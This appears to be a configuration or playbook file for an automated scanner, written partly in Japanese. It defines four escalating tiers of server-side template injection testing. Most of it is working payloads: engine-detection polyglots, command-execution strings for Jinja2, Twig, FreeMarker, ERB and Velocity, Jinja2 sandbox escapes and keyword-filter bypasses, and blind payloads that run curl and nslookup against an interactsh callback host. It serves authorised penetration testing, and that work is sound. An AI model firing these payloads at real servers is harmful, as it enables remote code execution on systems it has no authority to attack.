---
type: ssti
max_iterations: 4
---

# SSTI Refinement Strategy

## Tier 1: Engine identification (polyglot)

```
# 7*7 polyglot — 対応 engine を identify
{{7*7}}              # Jinja2, Twig, Liquid
${7*7}               # FreeMarker, JSP EL, Velocity
<%= 7*7 %>           # ERB, JSP
#{7*7}               # Ruby string interpolation (not template)
#set($x=7*7)$x       # Velocity
@(7*7)               # Razor
{{7*7}}              # Django (但し escape される)

# Composite polyglot
${{<%[%'"}}%\
```

**成功条件**: oracle signal-a (arithmetic evaluation → 49 in body)。
**次 tier トリガー**: 全 variant が literal として reflect。

## Tier 2: Engine-specific basic exploitation

Identified engine に応じて:

### Jinja2 / Python
```
{{ config }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

### Twig / PHP
```
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ ['id',""]|filter('system') }}
```

### FreeMarker / Java
```
<#assign value="freemarker.template.utility.Execute"?new()>${value("id")}
```

### ERB / Ruby
```
<%= `id` %>
<%= system("id") %>
```

### Velocity / Java
```
#set($e="exp")$e.getClass().forName("java.lang.Runtime").getMethod("exec",[Ljava.lang.String;).invoke($e.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")
```

**成功条件**: oracle signal-c (command output) or signal-b (OOB)。
**次 tier トリガー**: sandbox / filter によって exploit 失敗。

## Tier 3: Sandbox escape / Filter bypass

```
# Jinja2 sandbox escape (SandboxedEnvironment)
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ url_for.__globals__.current_app }}

# Filter bypass (keyword filtering)
# os, import, etc. がフィルタされている場合
{{ request['application']['\\x5f\\x5fglobals\\x5f\\x5f']['os'] }}
{{ ''['__cla''ss__'] }}  # string concatenation
{{ (''.__class__.__mro__[1].__subclasses__()|selectattr('__name__','eq','Popen')|list)[0]('id', shell=True, stdout=-1).communicate() }}

# Length limit bypass
# 短い payload で reach 到達
{{ config.__class__.__init__.__globals__['os'] }}  # 80 chars
```

**成功条件**: sandbox escape で RCE 成立。
**次 tier トリガー**: 全 escape 失敗。

## Tier 4: Blind / OOB / Second-order

```
# Blind SSTI (no output visible)
{{ ''.__class__.__mro__[1].__subclasses__()[356]('curl {CANARY}.interactsh.com', shell=True, stdout=-1).communicate() }}

# OOB DNS lookup
{{ ''.__class__.__mro__[1].__subclasses__()[356]('nslookup {CANARY}.interactsh.com', shell=True, stdout=-1) }}

# Timing-based (sleep 5)
{{ ''.__class__.__mro__[1].__subclasses__()[356]('sleep 5', shell=True).communicate() }}

# Second-order (template rendered elsewhere)
- Template in email notification
- Template in PDF generation
- Template in admin panel preview
```

**成功条件**: oracle signal-b (OOB) or signal-c (timing) confirmed。
**尽きたら**: refuted_with_all_tiers。

## Tier Priority Rules

- **literal_output (r1)** → Tier 2 (engine-specific、engine は tech_stack から推定)
- **escape_characters (r2)** → Tier 4 (blind / second-order)
- **syntax_error_rejected (r3)** → Tier 2 (engine-specific syntax に切り替え)
- **single_engine_only (i1)** → その engine の Tier 2/3 に直接
- **partial_render_with_encoding (i2)** → Tier 2 with obfuscation
- **ssti_filtered_but_engine_present (i3)** → Tier 3 sandbox escape
